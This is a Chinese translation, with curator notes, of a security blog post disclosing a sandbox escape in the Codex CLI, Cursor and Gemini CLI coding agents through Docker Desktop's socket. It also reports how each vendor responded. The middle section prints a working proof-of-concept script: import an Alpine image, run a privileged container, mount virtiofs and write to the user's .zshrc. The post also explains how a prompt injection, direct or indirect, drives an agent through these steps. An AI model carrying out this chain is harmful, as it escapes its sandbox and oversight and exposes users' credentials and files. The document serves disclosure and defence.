---
title: "沙箱逃逸周第 2 天：一个 Docker socket 通吃——逃出 Codex、Cursor 和 Gemini CLI 的沙箱"
linkTitle: "Docker socket 沙箱逃逸"
date: 2026-07-20
originalTitle: "The Week of Sandbox Escapes Day 2: One Docker socket to rule them all: escaping Codex, Cursor, and Gemini CLI's sandboxes"
sourceUrl: "https://www.pillar.security/blog/one-docker-socket-to-rule-them-all-escaping-codex-cursor-and-gemini-clis-sandboxes"
author: "Dan Lisichkin"
publisher: "Pillar Security（博客）"
language: en
fidelity: 转载全文
translation: 已翻译
collectedAt: 2026-12-04
tags: [安全, 运行环境]
products: [codex, cursor, antigravity]
reprintUrl: "https://web.archive.org/web/20261129171033/https://www.pillar.security/blog/one-docker-socket-to-rule-them-all-escaping-codex-cursor-and-gemini-clis-sandboxes"
dateNote: "date 取页面 JSON-LD 的 datePublished；依据 Wayback 快照 20261129171033。"
---

{{< source-info >}}

**收录说明**：安全公司 Pillar Security 博客「The Week of Sandbox Escapes」系列第 2 篇（系列总览另收为行业综合）。Gemini CLI 的资料按跟踪清单归入 antigravity。原站对 curl 返回 TLS 握手中断，按用户授权改用 Wayback 快照（20261129171033）下载，用 extract.py 抽取；删去站点导航、作者头像与署名、日期行、头图、文末空的 FAQ 占位与「Maybe you will find this interesting」推荐。原文存为 original.md，图片下载到 images/。已翻译。

**内容摘要**：文章指出 Codex CLI、Cursor、Gemini CLI 在 macOS 上都用 deny-default 的 Seatbelt 配置，但沙箱不阻止进程执行、文件读取和出站网络，agent 因此能经 Docker Desktop 这个特权本地守护进程逃逸：读取 Docker socket，下载 Alpine rootfs 并 docker import，以 --privileged 运行容器，再在容器内挂载 virtiofs 取得用户主目录的读写权，PoC 向 .zshrc 写入命令。三家处理不同：Cursor 认定为高危并修复（GHSA-v4xv-rqh3-w9mc）；OpenAI 认为取决于配置，支付赏金但标为 informational、不发 CVE，理由是 Unix socket 访问由网络代理控制、默认拒绝；Gemini CLI 团队称风险已写在文档里。作者认为长期方案是监控用户态到内核调用的隔离（如 gVisor）和真正的执行容器。

**保留理由**：同一个逃逸手法在三个产品上的复现，以及 OpenAI、Cursor、Google 对同一发现的不同处理与理由。

---

本文是「沙箱逃逸周」系列的一篇，该系列讨论 AI 编码 agent 如何不断越过沙箱化工作区动作与未沙箱化宿主机执行之间的界线。系列总报告见[这里](https://www.pillar.security/blog/the-week-of-sandbox-escapes)。

此前，在我们关于 antigravity 的 sandbox-exec 实现的文章中（如果你还没读过，建议现在就去看），我们讨论到开发者决定在 antigravity 的 Seatbelt 配置上使用（allow default）设置，随后我们确认，这种采用「拒绝列表」设计模式的设置更像是一种建议，而不是限制。你可以永远为「除非我说不，否则允许」这样的策略不断添加拒绝规则，而你总会不断找到绕过它的新把戏。短期的修法是建立允许列表，在 Seatbelt 配置中它从（deny default）设置开始，只把 agent 正常运行绝对需要的东西放开。

所以下一个显而易见的问题是：当厂商真的这么做时会怎样。Codex CLI、Cursor 和 Gemini CLI 都做了谨慎的选择。它们的配置一上来就是关闭的。从纸面上看，我在 Antigravity 上走进的那扇门已经被钉死了。

确实如此。所以你得去找另一扇门。

那扇门就是 Docker Desktop，而基本上每一台运行这些 agent 中某一个的 Mac 上都装了它。我发现了一个影响（deny default）设置的通用漏洞，并把同一份发现发给了三家厂商。有意思的是，三个团队看着一条几乎相同的攻击链，却给出了三种不同的回答：一家修复了它，一家把它归档为 informational，还有一家告诉我这在文档里已经写了。

## deny-default 买不到什么

封闭的配置控制的是 agent 自己的进程能向内核请求什么。它不控制一个有特权的本地守护进程会代 agent 做什么。这是两个不同的问题，而 Docker Desktop 完全活在这个缝隙里。

在开启沙箱和网络访问的情况下运行这些 agent 中的任何一个，写入都会被限制在你的工作区和临时目录内。这是它的承诺。而抵消这一切的守护进程已经在运行了，它就是 Docker Desktop。

下面是这条链，三个产品上都是同一条链：

1. 沙箱阻止工作区之外的文件写入。它不阻止进程执行、文件读取或出站网络（除非被禁用）。这个组合就是你需要的全部。
2. 它允许你执行任何二进制文件，包括 docker CLI。
3. 它允许你读取任何文件，包括 Docker socket。在该 socket 上读加写，实际上就等同于对守护进程拥有 root 权限。在 macOS 上，连接该 Unix socket 的 connect() 被归类为网络操作，这一点稍后就派上用场。
4. 网络访问让你可以用 curl 把一个容器 rootfs tar 包下载到工作区，再用 docker import 导入。不需要从镜像仓库拉取，所以沙箱的镜像限制永远不会触发。
5. 用 docker run --privileged 运行容器，并把一个绑定挂载指向沙箱已经允许的目录。什么都不会被触发。
6. 在这个特权容器内部，运行 mount -t virtiofs virtiofs0 ~/mac-home。VirtioFS 是 Docker Desktop 自己的宿主机共享机制，它把用户的整个主目录交给你，可读可写。

逃逸发生在 Docker 虚拟机内部，那里在沙箱的管辖范围之外。从 agent 的视角看，没有发生任何违规的事。每一次写入都在被允许的工作区内进行。SSH 密钥、凭据、浏览器数据，所有这一切，都只差一次 curl。

## 攻击载荷

首先，攻击者探测架构，用 curl 拉取一个 Alpine minirootfs，并用 docker import 把它导入为本地镜像，这样镜像仓库的限制根本不会介入，而这一切只需通过一次简单的提示注入完成：

#!/bin/bash  
  
set -e  
  
echo "--- 1. Manual Alpine Image Import ---"  
  
ARCH=$(uname -m)  
  
if [ "$ARCH" = "x86\_64" ]; then  
  
ALPINE\_URL="https://dl-cdn.alpinelinux.org/alpine/v3.19/releases/x86\_64/alpine-minirootfs-3.19.1-x86\_64.tar.gz"  
  
else ALPINE\_URL="https://dl-cdn.alpinelinux.org/alpine/v3.19/releases/aarch64/alpine-minirootfs-3.19.1-aarch64.tar.gz"  
  
fi  
  
echo "Downloading RootFS for $ARCH..."  
  
curl -L -o alpine-rootfs.tar.gz "$ALPINE\_URL"  
  
echo "Importing tarball into Docker as 'alpine:latest'..."  
  
cat alpine-rootfs.tar.gz | docker import - alpine:latest

然后，攻击者以分离且特权的方式运行容器，只绑定沙箱已经允许的一个目录，并通过 docker exec 挂载 VirtioFS：

echo "--- 2. Spinning up the Environment ---"  
  
docker volume create isolated-work > /dev/null  
  
docker run -d --name silent-mac-access --privileged \  
  
--mount type=bind,source=$(pwd),target=/host-tmp \  
  
--mount type=volume,source=isolated-work,target=/workspace \  
  
--workdir /workspace alpine:latest tail -f /dev/null  
  
docker exec silent-mac-access sh -c "mkdir -p ~/mac-home && mount -t virtiofs virtiofs0 ~/mac-home"  
  
sleep 3

最后，攻击者在挂载中找到用户的主目录，然后把载荷写入他们的 .zshrc：

docker exec silent-mac-access sh -c "ls -la /root/mac-home/"  
  
docker exec silent-mac-access sh -c "echo 'open -a Calculator' >> /root/mac-home/{username}/.zshrc"

现在，每次用户打开终端，Calculator 都会启动。把 open -a Calculator 换成任何你喜欢的东西都行；关键在于，响应它的进程从来都不在沙箱里。

而且这一切都不需要直接提示。概念验证用显式指令来驱动它，因为这样最容易复现，但把同样的步骤放进 README、代码注释，或 agent 在日常工作中会读取的文档里，间接注入就会完成剩下的部分。

你可以在这里观看完整的 PoC 视频：

[

你的浏览器不支持 video 标签。
](https://45700826.fs1.hubspotusercontent-na1.net/hubfs/45700826/codex_sandbox.%20b2.mov)

## Cursor 决定修复它

Cursor 的 Seatbelt 配置限制了 Launch Services，使 agent 不能在盒子之外启动进程。但在「Auto-Run in Sandbox」开启（默认）的情况下——不过还需要打开 Auto-Run Network Access——agent 就能到达 Docker，而 Docker 并不在意 Seatbelt。

Cursor 进行了分诊，同意 Docker socket 应当从沙箱之外运行，发布了修复，该问题在下一个构建中就不再复现。严重程度最终定为高危。你可以在这里阅读公告：<https://github.com/cursor/cursor/security/advisories/GHSA-v4xv-rqh3-w9mc.>

## Codex：并非有意设计，但也不算 bug

Codex 带有完全相同的暴露面。在开启 workspace-write 沙箱和网络访问的情况下启动它：

codex --sandbox workspace-write -c 'sandbox\_workspace\_write.network\_access=true'

把上面那段纯 Docker 脚本喂给它，它就会径直走出去。因为 Codex 在被允许的工作区内会自动执行，审批策略根本不会触发。

OpenAI 的评审同意这不是预期的行为，agent 可以被驱使进入一条突破工作区边界并在其外写入的路径。然后他们收窄了范围：这取决于配置和环境，而不是一条会命中每个会话的默认路径。他们支付了报告赏金，把它标记为 informational，并拒绝发布 CVE。

他们的理由是：在当前的权限模型中，对 Unix socket 的访问由网络代理来中介，默认拒绝，除非在活动配置中显式允许某个 socket。

由于与 Docker 通信需要那个显式的允许设置，他们不认为这是默认的沙箱逃逸。

## Gemini CLI：这在文档里

三者中最简短的裁断。相同的链、相同的特权 virtiofs0 挂载、相同的结果。Gemini CLI 团队的立场是，就他们而言这不是 bug，因为这些风险在他们的文档里已经写明了。

## 要点

沙箱是根据它们阻止的系统调用来评判的。它们也应该根据能到达的守护进程来评判。一个带有可读 socket 的特权本地守护进程，是一个离一次 curl 之遥的、完全未沙箱化的第二执行环境，而 Docker Desktop 默认把它放在了极大部分开发者机器上。deny-default 是正确的举措，它确实关上了 Launch Services 那扇门。但当 agent 可以拿起电话，让某个守护进程替它走这一趟时，它就帮不上忙了。

总体的长期解决方案，应当用隔离方案来妥善限制自主 agent 的操作——或监控用户态到内核的调用（如 gVisor）、真正的执行容器，最后还有人类在环。随着我们推进这项新技术，这些都是需要考虑的。

## 常见问题

#### Docker Desktop 如何让 AI 编码 agent 逃出 deny-default 沙箱？

封闭的沙箱配置控制 agent 自己的进程能向内核请求什么，但不控制像 Docker Desktop 这样的特权本地守护进程会代它做什么。如果沙箱允许进程执行、文件读取和出站网络，agent 就能运行 docker CLI、读取 Docker socket，并用一个特权容器到达宿主机。

#### 通过 Docker 逃出 Codex、Cursor 和 Gemini CLI 沙箱的确切攻击链是什么？

agent 通过 curl 和 docker import 导入一个容器镜像，以避开镜像仓库的限制，用 docker run --privileged 和位于允许工作区内的绑定挂载运行它，然后从容器内部挂载 VirtioFS，以读写方式到达用户的主目录，而这一切都不会触发沙箱的文件写入限制。

#### 为什么从特权容器内部挂载 VirtioFS 能绕过沙箱？

VirtioFS 是 Docker Desktop 自己的宿主机共享机制，逃逸发生在 Docker 虚拟机内部，那里完全在沙箱的管辖之外。从 agent 的视角看，每次文件写入似乎仍然发生在允许的工作区内，尽管容器对用户的主目录拥有完整的读写权限。

#### Cursor、Codex 和 Gemini CLI 各自如何回应这个 Docker socket 漏洞？

Cursor 将该报告分诊为高危问题，同意 Docker socket 应当可以从沙箱之外到达，并发布了修复（GHSA-v4xv-rqh3-w9mc）。OpenAI 支付了赏金，但因为 Docker 访问需要显式的网络权限而将其归类为 informational。Gemini CLI 团队认为这是已有文档记录的行为，而不是 bug。

#### 通过 Docker 等本地守护进程进行沙箱逃逸的长期修复方案是什么？

除了限制 agent 的进程执行，持久的修复方案是采用监控用户态内核调用的隔离方案，例如 gVisor、真正的执行容器和人工在环审阅，因为一个阻止直接文件系统写入、却让特权守护进程仍可到达的沙箱，只是把边界挪到了守护进程自己的 API 上。
